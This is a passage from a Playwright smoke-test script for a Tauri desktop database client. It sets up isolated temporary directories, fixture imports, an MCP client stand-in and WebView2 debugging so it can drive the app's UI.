// Smoke test of the real app: starts it with the WebView2 debugging port open and drives it
// with Playwright (CDP). It uses examples/demo and a temporary personal directory, so it does
// not touch the user's configuration or keychain.
//
// Requirements: the app and the CLI (for the MCP activity steps) built in one command, so DuckDB
// is compiled once, with the `e2e` feature that lets the app open WebView2's debugging port
// (CONTRIBUTING.md): npx tauri build --no-bundle -- -p spelaion-desktop -p spelaion-cli
// -p spelaion-plugin-fetch --features spelaion-desktop/e2e; Python, to make examples/demo/data/shop.db again at the start of every run
// (examples/demo/make-shop-db.py), and, for the PostgreSQL steps, testing/docker up.
//   node e2e/smoke.mjs [screenshots-dir] [--list] [--from <step>] [--only <step>]... [--skip <step>]...
// (step selection: e2e/steps.mjs and CONTRIBUTING.md).
// On Linux (WebKitGTK has no CDP port) run the Linux pass instead: node e2e/smoke-linux.mjs.

import { execFileSync, spawn } from "node:child_process";
import assert from "node:assert/strict";
import { once } from "node:events";
import { createServer } from "node:net";
import { createServer as createHttpServer } from "node:http";
import { crc32, deflateSync, gunzipSync } from "node:zlib";
import { createCipheriv } from "node:crypto";
import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, renameSync, rmdirSync, rmSync, writeFileSync } from "node:fs";
import { hostname, tmpdir, userInfo } from "node:os";
import { basename, dirname, join, resolve } from "node:path";
import { chromium } from "playwright-core";
import { commandLines, requestClose } from "./processes.mjs";
import { ROWS, RUN_TIME, webviewPage } from "./cdpPage.mjs";
import { parseStepArguments, runSelectedSteps } from "./steps.mjs";

if (process.platform === "linux") {
  console.error("smoke.mjs drives WebView2 over CDP; on Linux run node e2e/smoke-linux.mjs (AGENTS.md)");
  process.exit(2);
}

// SPELAION_E2E_UNTIL must name a step of this file: a renamed step would otherwise let the run
// go on past where it was meant to stop (CI stops before the steps that need testing/docker).
if (process.env.SPELAION_E2E_UNTIL && !readFileSync(import.meta.filename, "utf8").includes(`step(${JSON.stringify(process.env.SPELAION_E2E_UNTIL).slice(0, -1)}`)) {
  console.error(`SPELAION_E2E_UNTIL="${process.env.SPELAION_E2E_UNTIL}" is not the start of any step's text in smoke.mjs`);
  process.exit(2);
}

// Step selection (SDB-618, e2e/steps.mjs): --list prints the steps; --from, --only and --skip run
// a copy of this file without the steps left out. Without them nothing here changes the run.
const stepArguments = parseStepArguments(process.argv.slice(2));
if (stepArguments.list || stepArguments.active || stepArguments.checkNeeds || stepArguments.eachAlone) process.exit(await runSelectedSteps(import.meta.filename, stepArguments));

const root = resolve(import.meta.dirname, "../../..");
// The build under test (SDB-80): SPELAION_E2E_EXE, else the release build in CARGO_TARGET_DIR when
// it is set (several checkouts may share one), else in this checkout's target. The CLI is
// SPELAION_E2E_CLI, else the one beside the app: both are built by the same command.
const executableSuffix = process.platform === "win32" ? ".exe" : "";
const exe = resolve(process.env.SPELAION_E2E_EXE ?? join(resolve(root, process.env.CARGO_TARGET_DIR || "target"), "release", "spelaion-desktop" + executableSuffix));
const cli = resolve(process.env.SPELAION_E2E_CLI ?? join(dirname(exe), "spelaiondb" + executableSuffix));
const demo = join(root, "examples/demo");
const dockerKeys = join(root, "testing", "docker", "keys");
preflight();

/** Says at once what the run would stop on later, and how to get it (SDB-80): the app, and,
 *  when the run reaches the steps that need testing/docker, its test keys (not in git, so a
 *  fresh checkout has none) and that they are the ones the running bastions accept. */
function preflight() {
  const problems = [];
  if (!existsSync(exe)) {
    problems.push(`${exe} is missing: in apps/desktop, run npx tauri build --no-bundle -- -p spelaion-desktop -p spelaion-cli -p spelaion-plugin-fetch --features spelaion-desktop/e2e (CONTRIBUTING.md), or point SPELAION_E2E_EXE at that build`);
  }
  if (reachesTestingDocker()) {
    const running = testingDockerFolder();
    const elsewhere = running && running.toLowerCase() !== resolve(root, "testing", "docker").toLowerCase() ? running : null;
    const getKeys = elsewhere
      ? `testing/docker is running from ${elsewhere}, whose bastions accept only that checkout's keys: copy ${join(elsewhere, "keys")} to ${dockerKeys}`
      : "run bash testing/docker/gen-keys.sh, then docker compose -f testing/docker/compose.yaml up -d --wait (testing/docker/README.md)";
    const missing = ["id_ed25519", "id_ed25519_pass", "ca.crt"].filter((file) => !existsSync(join(dockerKeys, file)));
    if (missing.length) {
      problems.push(`the test keys ${missing.map((file) => join(dockerKeys, file)).join(", ")} are missing (they are generated, not in git): ${getKeys}`);
    } else if (elsewhere) {
      const ours = readFileSync(join(dockerKeys, "id_ed25519.pub"), "utf8").trim().split(/\s+/)[1];
      let accepted = null;
      try {
        accepted = readFileSync(join(elsewhere, "keys", "authorized_keys"), "utf8");
      } catch {
        // Not readable from here: the run finds out at its first tunnel.
      }
      if (ours && accepted !== null && !accepted.includes(ours)) {
        problems.push(`${join(dockerKeys, "id_ed25519")} is not a key the running bastions accept: ${getKeys}`);
      }
    }
  }
  if (problems.length) {
    for (const problem of problems) console.error(problem);
    process.exit(2);
  }
}

/** Whether this run reaches a step that needs testing/docker: one at or after "direct
 *  PostgreSQL" (the first, as for CI's cut and full-smoke.ps1's -ManualHalf) that is still in the
 *  file being run (a selection's copy keeps every line where it was, blanking the steps left out)
 *  and not after SPELAION_E2E_UNTIL's step. */
function reachesTestingDocker() {
  const original = readFileSync(join(import.meta.dirname, "smoke.mjs"), "utf8").split("\n");
  // A step's own line starts with its call (this function's lines never do).
  const first = original.findIndex((line) => /^\s*(await )?step\("direct PostgreSQL/.test(line));
  const running = readFileSync(import.meta.filename, "utf8").split("\n");
  const until = process.env.SPELAION_E2E_UNTIL
    ? running.findIndex((line) => line.includes(`step(${JSON.stringify(process.env.SPELAION_E2E_UNTIL).slice(0, -1)}`))
    : -1;
  const last = until >= 0 ? until : running.length - 1;
  for (let at = Math.max(first, 0); at <= last; at++) if (/\bstep\(/.test(running[at])) return true;
  return false;
}

/** The folder of the testing/docker whose containers run now (Compose's working_dir label), or
 *  null when none runs or Docker does not answer. */
function testingDockerFolder() {
  const compose = readFileSync(join(root, "testing", "docker", "compose.yaml"), "utf8");
  const project = process.env.COMPOSE_PROJECT_NAME ?? /^name:\s*(\S+)/m.exec(compose)?.[1];
  if (!project) return null;
  try {
    const folders = execFileSync("docker", ["ps", "--filter", `label=com.docker.compose.project=${project}`, "--format", '{{.Label "com.docker.compose.project.working_dir"}}'], { encoding: "utf8", timeout: 20_000, stdio: ["ignore", "pipe", "ignore"] });
    const folder = folders.split(/\r?\n/).find((line) => line.trim());
    return folder ? resolve(folder.trim()) : null;
  } catch {
    return null;
  }
}
/** A 256 px map tile (PNG): a light square with a darker edge, served by the smoke's own tile
 *  server so tiles are tested without leaving this computer. */
function tilePng() {
  const size = 256;
  const raw = Buffer.alloc((size * 3 + 1) * size);
  for (let y = 0; y < size; y++) {
    raw[y * (size * 3 + 1)] = 0;
    for (let x = 0; x < size; x++) {
      const edge = x === 0 || y === 0;
      const at = y * (size * 3 + 1) + 1 + x * 3;
      raw[at] = edge ? 170 : 222;
      raw[at + 1] = edge ? 190 : 234;
      raw[at + 2] = edge ? 170 : 222;
    }
  }
  const chunk = (type, data) => {
    const head = Buffer.alloc(8);
    head.writeUInt32BE(data.length);
    head.write(type, 4, "ascii");
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(crc32(Buffer.concat([head.subarray(4), data])));
    return Buffer.concat([head, data, crc]);
  };
  const header = Buffer.alloc(13);
  header.writeUInt32BE(size, 0);
  header.writeUInt32BE(size, 4);
  header[8] = 8;
  header[9] = 2;
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk("IHDR", header),
    chunk("IDAT", deflateSync(raw)),
    chunk("IEND", Buffer.alloc(0)),
  ]);
}

const shots = resolve(stepArguments.screenshots ?? join(import.meta.dirname, "screenshots"));
const userDir = mkdtempSync(join(tmpdir(), "spelaion-e2e-"));
// Which checkout's run this folder is: scripts/full-smoke.ps1 removes only its own (SDB-80).
writeFileSync(join(userDir, "e2e-checkout.txt"), root);
// WebView2's debugging port: SPELAION_E2E_PORT, else a free one, so runs at the same time never
// attach to each other's app (SDB-80).
const port = process.env.SPELAION_E2E_PORT ? Number(process.env.SPELAION_E2E_PORT) : await freePort();
if (!Number.isInteger(port) || port < 1024 || port > 65535) {
  console.error(`SPELAION_E2E_PORT="${process.env.SPELAION_E2E_PORT}" is not a port from 1024 to 65535`);
  process.exit(2);
}
// The MCP page's AI clients: their files under this folder, and a stand-in for the CLI.
const clientsHome = join(userDir, "ai-clients");
// Files a real DataGrip wrote (crates/spelaion-config/tests/fixtures/datagrip/README.md).
const datagripFixtures = join(root, "crates/spelaion-config/tests/fixtures/datagrip");
const datagripJetbrains = join(datagripFixtures, "JetBrains");
const datagripProject = join(datagripFixtures, "DataGripProjects", "default");
// Files a real TablePlus wrote (crates/spelaion-config/tests/fixtures/tableplus/README.md).
const tableplusFixtures = join(root, "crates/spelaion-config/tests/fixtures/tableplus");
// The connections.xml a real MySQL Workbench wrote (crates/spelaion-config/tests/fixtures/workbench/README.md),
// copied into a Workbench folder of the test's own with a stand-in vault file, as Workbench for
// Windows leaves one once a password is stored: it is noticed, never opened.
const workbenchHome = join(userDir, "mysql-workbench");
mkdirSync(workbenchHome, { recursive: true });
copyFileSync(join(root, "crates/spelaion-config/tests/fixtures/workbench/Workbench/connections.xml"), join(workbenchHome, "connections.xml"));
writeFileSync(join(workbenchHome, "workbench_user_data.dat"), "not a vault");
const fakeCli = join(userDir, process.platform === "win32" ? "spelaiondb.exe" : "spelaiondb");
writeFileSync(fakeCli, "");
const editSmokeComplete = Symbol("edit smoke complete");
const untilComplete = Symbol("smoke complete up to SPELAION_E2E_UNTIL");
mkdirSync(shots, { recursive: true });

/** A local port nothing listens on right now. */
async function freePort() {
  const server = createServer();
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  const { port } = server.address();
  server.close();
  await once(server, "close");
  return port;
}

/** The export dialog's format (ADR-100): CSV, Excel, JSON and SQL are segments of its
 *  segmented control (a radio group); the other formats are under "Other", in a select. */
const EXPORT_SEGMENTS = { csv: "CSV", xlsx: "Excel", json: "JSON", sqlInsert: "SQL" };
async function chooseExportFormat(dialog, format) {
  const segments = dialog.getByRole("radiogroup", { name: "Format" });
  const segment = EXPORT_SEGMENTS[format];
  if (segment) {
    await segments.getByRole("radio", { name: segment, exact: true }).click();
    return;
  }
  await segments.getByRole("radio", { name: "Other", exact: true }).click();
  await dialog.getByRole("combobox", { name: "Other format" }).selectOption(format);
}
/** The export dialog's chosen format, as `chooseExportFormat` names it. */
async function exportFormat(dialog) {
  const chosen = await dialog.getByRole("radiogroup", { name: "Format" }).locator('[role="radio"][aria-checked="true"]').getAttribute("data-value");
  return chosen === "other" ? dialog.getByRole("combobox", { name: "Other format" }).inputValue() : chosen;
}

function startApp(extraEnv = {}, extraArgs = []) {
  return spawn(exe, [demo, ...extraArgs], {
    env: {
      ...process.env,
      ...extraEnv,
      SPELAION_USER_DIR: userDir,
      // Its window is kept out of the user's way (SDB-274, CONTRIBUTING.md): it opens without
      // taking the foreground and is moved left of every monitor at once, at its usual size, so the user's real
      // mouse and keyboard cannot reach it while they use the computer. Chromium would stop
      // drawing a window it sees as hidden: these flags keep it drawing and its timers running.
      // SPELAION_E2E_SHOW_WINDOW=1 opens it on screen, to watch a run.
      ...(process.env.SPELAION_E2E_SHOW_WINDOW === "1" ? {} : { SPELAION_E2E_OFFSCREEN: "1" }),
      // WebView2's switches, passed by the app itself (webview_args.rs): GitHub's Windows runners
      // ignore WebView2's own WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS (SDB-155).
      SPELAION_E2E_WEBVIEW2_ARGUMENTS: [
        `--remote-debugging-port=${port}`,
        "--disable-features=CalculateNativeWinOcclusion",
        "--disable-backgrounding-occluded-windows",
        "--disable-renderer-backgrounding",
        "--disable-background-timer-throttling",
      ].join(" "),
      // Its own WebView2 profile: an installed SpelaionDB that is open (same app identifier)
      // would otherwise share it and the second webview fails to start.
      WEBVIEW2_USER_DATA_FOLDER: join(userDir, "webview2"),
      // kubectl only ever sees the test cluster (or nothing), never the user's clusters.
      KUBECONFIG: process.env.SPELAION_TEST_K8S ?? join(userDir, "no-kubeconfig"),
      // No request to GitHub for updates: the run must not depend on the network (ADR-021).
      SPELAION_NO_UPDATES: "1",
      // The MCP page never reads or writes the user's AI clients' files (ADR-033).
      SPELAION_MCP_CLIENTS_HOME: clientsHome,
      SPELAION_CLI: fakeCli,
      // The DataGrip import reads the repository's fixtures, never the user's JetBrains files.
      SPELAION_JETBRAINS_DIR: datagripJetbrains,
      // The TablePlus import reads the repository's fixtures, never the user's TablePlus folder.
      SPELAION_TABLEPLUS_DIR: join(tableplusFixtures, "com.tinyapp.TablePlus"),
      // The MySQL Workbench import reads the repository's fixture, never the user's Workbench folder.
      SPELAION_WORKBENCH_DIR: workbenchHome,
      // The pgAdmin import never opens the user's pgadmin4.db: this folder has none.
      SPELAION_PGADMIN_DIR: join(userDir, "no-pgadmin"),
      // The Beekeeper Studio import never opens the user's app.db: this folder has none.
      SPELAION_BEEKEEPER_DIR: join(userDir, "no-beekeeper"),
      // The list of clients to import from (SDB-446) looks at every client at once: never the
      // user's DBeaver workspace, nor HeidiSQL's sessions in the user's registry.
      SPELAION_DBEAVER_DIR: join(userDir, "no-dbeaver"),
      SPELAION_HEIDISQL_REGISTRY: "off",
    },
    windowsHide: true,
    stdio: "inherit",
  });
}

// What a run can leave in the demo repository's connections when it stops halfway (SDB-276):
// Shop (SQLite) moved into docker/ or docker/eu/, and the duplicated MySQL connection. Every run
// puts them back before the app starts and again at its end, so a failed run never breaks the
// next one (two connections named "Shop (SQLite)" fail its first step).
const demoConnections = join(demo, ".spelaion", "connections");
const shopFile = join(demoConnections, "shop.toml");
const movedShops = [join(demoConnections, "docker", "shop.toml"), join(demoConnections, "docker", "eu", "shop.toml")];
function restoreDemoConnections() {
  for (const moved of movedShops) {
    if (!existsSync(moved)) continue;
    // A moved shop.toml is the same file, byte for byte: it goes back when shop.toml is gone.
    if (existsSync(shopFile)) rmSync(moved);
    else renameSync(moved, shopFile);
  }
  try {
    rmdirSync(join(demoConnections, "docker", "eu"));
  } catch {
    // Not there, or something else is in it: left as it is.
  }
  for (const copy of ["mysql-copy.toml", "mysql-copy-2.toml"]) rmSync(join(demoConnections, "docker", copy), { force: true });
  // The databases list the SDB-396 step adds to MySQL (Docker), if a run stopped before it
  // took it out again.
  const mysqlFile = join(demoConnections, "docker", "mysql.toml");
  const mysqlText = readFileSync(mysqlFile, "utf8");
  const withoutList = mysqlText.replace(/^databases = .*\r?\n/m, "");
  if (withoutList !== mysqlText) writeFileSync(mysqlFile, withoutList);
}
restoreDemoConnections();

// The run changes the demo's shop.db (the column editor rebuilds product, among others), so
// every run starts from a fresh one: a later run would otherwise find nothing to change.
try {
  execFileSync(process.platform === "win32" ? "python" : "python3", [join(demo, "make-shop-db.py")], { stdio: "inherit" });
} catch (error) {
  console.error(`The demo database ${join(demo, "data", "shop.db")} could not be made: every run makes it again with examples/demo/make-shop-db.py, which needs Python 3 on the PATH (${error.message})`);
  rmSync(userDir, { recursive: true, force: true });
  process.exit(2);
}
// The first start meets a local store it cannot open (SDB-283): the one 0.8.0 met, schema 10 by
// its version with a development build's history table, without `cancelled`. The startup
// dialog is answered "Start with a new local store" by SPELAION_E2E_STARTUP_CHOICE, so no
// window reaches the user's screen; the first step checks the old file was kept beside the new
// one and the log says why.
mkdirSync(join(userDir, "db"), { recursive: true });
execFileSync(process.platform === "win32" ? "python" : "python3", [
  "-c",
  [
    "import sqlite3, sys",
    "c = sqlite3.connect(sys.argv[1])",
    "c.executescript('create table history (id integer primary key, at_ms integer not null, workspace text not null, connection text not null, statement text not null, duration_ms integer not null, rows integer not null, error text); create table personal_settings (key text primary key, value text not null); pragma user_version = 10;')",
    "c.close()",
  ].join("\n"),
  join(userDir, "db", "state.db"),
]);
let app = startApp({ SPELAION_E2E_STARTUP_CHOICE: "start-over" });

/** Starts `spelaiondb mcp` as an AI client would (stdio, JSON-RPC), as the client
 *  "smoke-agent", and calls `list_connections`. `call` sends a tool call and resolves with its
 *  result (calls may wait at once: a write waiting for the person's approval); `end` closes it.
 *  Needs the CLI, built with the app (see the top). */
async function startAgent(workspace = demo) {
  if (!existsSync(cli)) throw new Error(`${cli} is missing: in apps/desktop, run npx tauri build --no-bundle -- -p spelaion-desktop -p spelaion-cli, or point SPELAION_E2E_CLI at it`);
  const agent = spawn(cli, ["mcp", "--workspace", workspace], {
    env: { ...process.env, SPELAION_USER_DIR: userDir },
    stdio: ["pipe", "pipe", "inherit"],
  });
  let buffer = "";
  const waiting = new Map();
  agent.stdout.setEncoding("utf8");
  agent.stdout.on("data", (chunk) => {
    buffer += chunk;
    let newline;
    while ((newline = buffer.indexOf("\n")) >= 0) {
      const message = JSON.parse(buffer.slice(0, newline));
      buffer = buffer.slice(newline + 1);
      waiting.get(message.id)?.(message);
    }
  });
  let next = 1;
  const request = (method, params) =>
    new Promise((done, fail) => {
      const id = next++;
      // A write may wait for the person's approval: at most the wait the user chose.
      const timer = setTimeout(() => fail(new Error(`${method}: no answer`)), 150_000);
      waiting.set(id, (message) => {
        clearTimeout(timer);
        if (message.error) fail(new Error(`${method}: ${JSON.stringify(message.error)}`));
        else done(message.result);
      });
      agent.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
    });
  await request("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "smoke-agent", version: "1.0" } });
  agent.stdin.write(JSON.stringify({ jsonrpc: "2.0", method: "notifications/initialized" }) + "\n");
  await request("tools/call", { name: "list_connections", arguments: {} });
  return {
    call: (name, args) => request("tools/call", { name, arguments: args }),
    end: async () => {
      agent.stdin.end();
      await once(agent, "exit");
    },
  };
}

/** Runs `spelaiondb mcp` as an AI client would: `list_connections`, then each call in turn. */
async function agentSession(calls, workspace = demo) {
  const agent = await startAgent(workspace);
  for (const [name, args] of calls) await agent.call(name, args);
  await agent.end();
}

async function stopApp() {
  if (app.exitCode !== null || app.signalCode !== null) return;
  const exited = once(app, "exit");
  app.kill();
  await exited;
}

/** Closes the app like its window's close button (WM_CLOSE), so its exit code runs. */
async function closeApp() {
  const exited = once(app, "exit");
  requestClose(app.pid);
  const timeout = new Promise((_, reject) => setTimeout(() => reject(new Error("the app did not close")), 15_000));
  await Promise.race([exited, timeout]);
}

/** `kubectl` processes started with the test cluster's kubeconfig. */
function testKubectls() {
  const kubeconfig = process.env.SPELAION_TEST_K8S.replaceAll("\\", "/").toLowerCase();
  return commandLines("kubectl").filter((line) => line.replaceAll("\\", "/").toLowerCase().includes(kubeconfig));
}

/** The app's page. Its window never has the foreground (SDB-274), so the page is told it has
 *  the focus, as it would in a window the user is working in: focus and blur events, `:focus`
 *  and `document.hasFocus()` behave as they do for a user. */
async function appPage() {
  // Every start (the first and each restart) waits for WebView2's context and page.
  const page = await webviewPage(browser);
  const cdp = await page.context().newCDPSession(page);
  await cdp.send("Emulation.setFocusEmulationEnabled", { enabled: true });
  watchContentSecurityPolicy(page);
  return page;
}

// The window's Content Security Policy (SDB-127, tauri.conf.json): anything it refuses is a
// failure, reported at the next step. WebView2 logs each refusal to the console; pages loaded
// from now on also report every `securitypolicyviolation` event there.
const cspViolations = [];
function watchContentSecurityPolicy(page) {
  page.on("console", (message) => {
    const text = message.text();
    if (/Content Security Policy|securitypolicyviolation/i.test(text)) cspViolations.push(text);
  });
  void page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => {
      console.error(`securitypolicyviolation: ${event.violatedDirective} refused ${event.blockedURI || "inline"} (${event.sourceFile}:${event.lineNumber})`);
    });
  }).catch(() => {});
}
function checkContentSecurityPolicy() {
  if (cspViolations.length) throw new Error(`the Content Security Policy refused something:\n${cspViolations.join("\n")}`);
}

async function connect() {
  for (let i = 0; i < 60; i++) {
    if (app.exitCode !== null || app.signalCode !== null) {
      throw new Error(`the app ended (${app.exitCode ?? app.signalCode}) before it opened the debugging port`);
    }
    try {
      return await chromium.connectOverCDP(`http://127.0.0.1:${port}`);
    } catch {
      await new Promise((r) => setTimeout(r, 500));
    }
  }
  throw new Error(
    `the app is running but did not open the debugging port ${port} in 30 s (was it built with --features spelaion-desktop/e2e? CONTRIBUTING.md)\n${startDiagnostics()}`,
  );
}

/** What a start that never opened the debugging port left, to tell a webview that never started
 *  from one started without the port (CI has no screen to look at): WebView2's processes and
 *  whether they carry the port, and on Windows a picture of the desktop next to the screenshots. */
function startDiagnostics() {
  const lines = [];
  try {
    const webviews = commandLines(process.platform === "win32" ? "msedgewebview2" : "WebKitWebProcess");
    lines.push(`webview processes: ${webviews.length}, with --remote-debugging-port=${port}: ${webviews.filter((l) => l.includes(`--remote-debugging-port=${port}`)).length}`);
    // The browser process carries every switch WebView2 was given; the others are its children.
    const browserProcess = webviews.find((l) => l.includes("--embedded-browser-webview")) ?? webviews[0];
    if (browserProcess) lines.push(`  browser process: ${browserProcess}`);
  } catch (e) {
    lines.push(`could not list the webview processes: ${e.message}`);
  }
  if (process.platform === "win32") {
    const picture = join(shots, "desktop-at-start.png");
    try {
      execFileSync("powershell", ["-NoProfile", "-Command", [
        "Add-Type -AssemblyName System.Windows.Forms, System.Drawing",
        "$b = [System.Windows.Forms.SystemInformation]::VirtualScreen",
        "$i = New-Object System.Drawing.Bitmap $b.Width, $b.Height",
        "[System.Drawing.Graphics]::FromImage($i).CopyFromScreen($b.Left, $b.Top, 0, 0, $i.Size)",
        `$i.Save('${picture.replaceAll("'", "''")}')`,
      ].join("; ")], { stdio: "ignore" });
      lines.push(`the desktop: ${picture}`);
    } catch (e) {
      lines.push(`could not take a picture of the desktop: ${e.message}`);
    }
  }
  return lines.join("\n");
}

let failed = false;
// The step that is running, named when the run fails (CI's error reads it).
let currentStep = "starting the app";
// The demo's shop.toml is changed during the run (ADR-022) and always put back.
const shopOriginal = readFileSync(shopFile, "utf8");
let browser;
try {
  browser = await connect();
  let page = await appPage();
  page.setDefaultTimeout(30_000);
  // A screenshot waits for the page's running transitions and finite animations (at most
  // 500 ms) first: a step that has just switched the theme would otherwise catch the 120 ms
  // colour transitions half way, with grey text on a grey surface. Endless ones (spinners) are
  // not waited for.
  const settled = () => page.evaluate((cap) => Promise.race([
    Promise.all(document.getAnimations()
      .filter((animation) => Number.isFinite(animation.effect?.getComputedTiming().endTime))
      .map((animation) => animation.finished.catch(() => {}))),
    new Promise((done) => setTimeout(done, cap)),
  ]), 500);
  const shot = async (name) => {
    await settled();
    await page.screenshot({ path: join(shots, `${name}.png`) });
  };
  // The other theme for a screenshot, where Settings cannot open (over a dialog or a question):
  // what preferences.ts applyTheme does (the attribute, then the event the result grid, a
  // canvas, repaints on), then two frames so the shot has the new colors. Returns the function
  // that puts the theme back.
  const lookOf = async (theme) => {
    const before = await page.evaluate(async (value) => {
      const previous = document.documentElement.dataset.theme;
      document.documentElement.dataset.theme = value;
      window.dispatchEvent(new Event("spelaion-themechange"));
      await new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done)));
      return previous;
    }, theme);
    return () => lookOf(before);
  };
  const darkShot = async (name) => {
    const back = await lookOf("dark");
    await shot(name);
    await back();
  };
  // An engine mark drew its file: the mask, painted, or the multicolored file as the background
  // (ADR-099, ADR-103: `.engine-mark`, its mask in `--mark`).
  const markDrawn = (locator) => locator.evaluate(async (mark) => {
    const url = /^url\("(.+)"\)$/.exec(mark.style.getPropertyValue("--mark").trim())?.[1];
    if (!url) return false;
    const image = new Image();
    image.src = url;
    try { await image.decode(); } catch { return false; }
    const style = getComputedStyle(mark);
    return image.naturalWidth > 0 && (style.backgroundImage !== "none" || style.backgroundColor !== "rgba(0, 0, 0, 0)");
  });
  // The folder menu (SDB-397, ADR-075): Add folder… adds a folder beside the open ones
  // (`__spelaionOpenFolder` answers the folder chooser); each open folder has its Close.
  const folderMenu = () => page.getByRole("menu", { name: "Folders" });
  const addFolderFromMenu = async (folder) => {
    await page.evaluate((target) => (window.__spelaionOpenFolder = target), folder);
    await page.getByTitle("Add or close folders").click();
    await folderMenu().getByRole("menuitem", { name: "Add folder…" }).click();
    await folderMenu().waitFor({ state: "detached" });
    // Open once the core lists it and the menu's button is usable again.
    await page.waitForFunction(async (target) => {
      const { folders } = await window.__TAURI_INTERNALS__.invoke("list_folders");
      const fold = (path) => path.replace(/[\\/]+$/, "").replaceAll("\\", "/").toLowerCase();
      return folders.some((f) => fold(f.path) === fold(target)) && !document.querySelector(".folder-menu-button")?.disabled;
    }, folder);
    await page.evaluate(() => delete window.__spelaionOpenFolder);
  };
  const closeFolderFromMenu = async (name) => {
    await page.getByTitle("Add or close folders").click();
    await folderMenu().getByRole("menuitem", { name: `Close ${name}`, exact: true }).click();
    await folderMenu().waitFor({ state: "detached" });
  };
  // SPELAION_E2E_UNTIL=<the start of a step's text>: the run stops as a pass when the step
  // after that one begins, to repeat one step without the whole run.
  let untilReached = false;
  // `options` is read by e2e/steps.mjs only: `setup: true` (always run) and `needs` (SDB-618).
  const step = (text, options) => {
    checkContentSecurityPolicy();
    if (untilReached) throw untilComplete;
    currentStep = text;
    if (process.env.SPELAION_E2E_UNTIL && text.startsWith(process.env.SPELAION_E2E_UNTIL)) untilReached = true;
    console.log(`· ${text}`);
  };

  async function newQuery(connection, sql) {
    // Double-clicking a connection opens a new query on it (its row has no buttons, SDB-102).
    // A name matches any row containing it; a RegExp is matched against the row's label alone,
    // for a name that imported connections also contain (`/^analytics$/`).
    const label = connection instanceof RegExp
      ? page.locator(".connection-row > .label", { hasText: connection })
      : page.locator(`.connection-row:has-text("${connection}") > .label`);
    await label.dblclick();
    const panel = page.locator(".tab-panel:not([hidden])");
    // Preserve the run-time password checks below: cancel the new tab's initial prompt,
    // then Run will ask again. Connections that need no prompt finish normally.
    await page.waitForFunction(() => {
      const panel = document.querySelector(".tab-panel:not([hidden])");
      return panel?.querySelector(".status-connected, .status-disconnected") || document.querySelector('[role="dialog"] input[type="password"]');
    });
    if (await page.locator('[role="dialog"] input[type="password"]').count()) {
      await page.getByRole("dialog").getByRole("button", { name: "Cancel", exact: true }).click();
    }
    await panel.locator(".status-connecting").waitFor({ state: "detached" });
    await panel.locator(".cm-content").click();
    // insertText does not trigger autocompletion (Enter would accept a suggestion).
    await page.keyboard.insertText(sql);
    return panel;
  }
  // The active tab when it is a query tab, else a new one on Shop: in a full run the steps before
  // leave a query tab active, a step run alone may not (SDB-656).
  async function shopQueryTab() {
    const panel = page.locator(".tab-panel:not([hidden])");
    if (!(await panel.locator(".cm-content").count())) await newQuery("Shop (SQLite)", "");
  }
  async function run(panel) {
    // The tab ignores the shortcut while it cannot start a run: while it connects, and while a
    // server whose tabs choose a database (SQL Server, MySQL, MariaDB) lists its databases just
    // after connecting. "Run script" is disabled exactly then, so the run waits for it (SDB-520).
    // A press while a run is going (Cancel shows instead of Run) is ignored as before, never
    // waited for; "attached", since maximized results hide the editor's toolbar.
    await panel.locator('.editor-action-cancel, .editor-action-run[aria-label="Run script"]:enabled').first().waitFor({ state: "attached" });
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+Shift+Enter");
  }
  // A grid menu's submenu (Filter ▸, Copy ▸…), opened by focusing its item: the menu opens it
  // when the item has the focus, as with the keyboard. A hover is not deterministic: when the
  // menu opens with that item already under the pointer, moving onto it fires no mouseenter
  // and the submenu never opens (SDB-420).
  async function openSubmenu(item) {
    await item.waitFor();
    await item.focus();
    await item.page().waitForFunction((el) => el.getAttribute("aria-expanded") === "true", await item.elementHandle());
  }
  async function replaceQuery(panel, sql) {
    await panel.locator(".cm-content").click();
    await page.keyboard.press("Control+A");
    await page.keyboard.insertText(sql);
  }
  // An element's box once it has stopped moving: the same in two checks a few frames apart.
  async function settledBox(locator) {
    const deadline = Date.now() + 10_000;
    let previous = null;
    for (;;) {
      const box = await locator.boundingBox();
      if (box && previous && ["x", "y", "width", "height"].every((key) => box[key] === previous[key])) return box;
      if (Date.now() > deadline) throw new Error(`the box of ${locator} kept moving: ${JSON.stringify(previous)} → ${JSON.stringify(box)}`);
      previous = box;
      await page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
    }
  }
  // Two frames drawn: what a key, a click or an answer already in the page changes is on screen
  // by then (its handler ran when the event was dispatched, and React drew the state it set).
  // A check that something did not happen waits for this instead of a fixed sleep (SDB-654).
  const twoFrames = () => page.evaluate(() => new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done))));
  // Scrolls a grid sideways and returns where it is once the browser has delivered the scroll
  // and drawn two frames, not after a fixed sleep (SDB-624).
  async function scrollGridTo(grid, left) {
    return grid.evaluate((el, target) => new Promise((done) => {
      el.scrollLeft = target;
      requestAnimationFrame(() => requestAnimationFrame(() => done(el.scrollLeft)));
    }), left);
  }
  /** Opens the result's side panel with the strip's one button (it opens on Cell) unless it is
   *  open, then shows `view` with the panel's tab of that name ("References", "Numbers"…). */
  async function showSideView(panel, view) {
    const toggle = panel.getByRole("button", { name: "Cell value panel" });
    if ((await toggle.getAttribute("aria-pressed")) !== "true") await toggle.click();
    const tab = panel.locator(".viewer-panel").getByRole("group", { name: "View", exact: true }).getByRole("button", { name: view, exact: true });
    await tab.click();
  }
  /** Waits until the side panel offers a References tab (the core knows the result's table and
   *  its keys), opening the panel with the strip's button for it and closing it again. */
  async function referencesOffered(panel) {
    const toggle = panel.getByRole("button", { name: "Cell value panel" });
    if ((await toggle.getAttribute("aria-pressed")) !== "true") await toggle.click();
    await panel.locator(".viewer-panel").getByRole("group", { name: "View", exact: true }).getByRole("button", { name: "References", exact: true }).waitFor();
    await toggle.click();
    await panel.locator(".viewer-panel").waitFor({ state: "detached" });
  }
  async function waitForHistoryCount(count) {
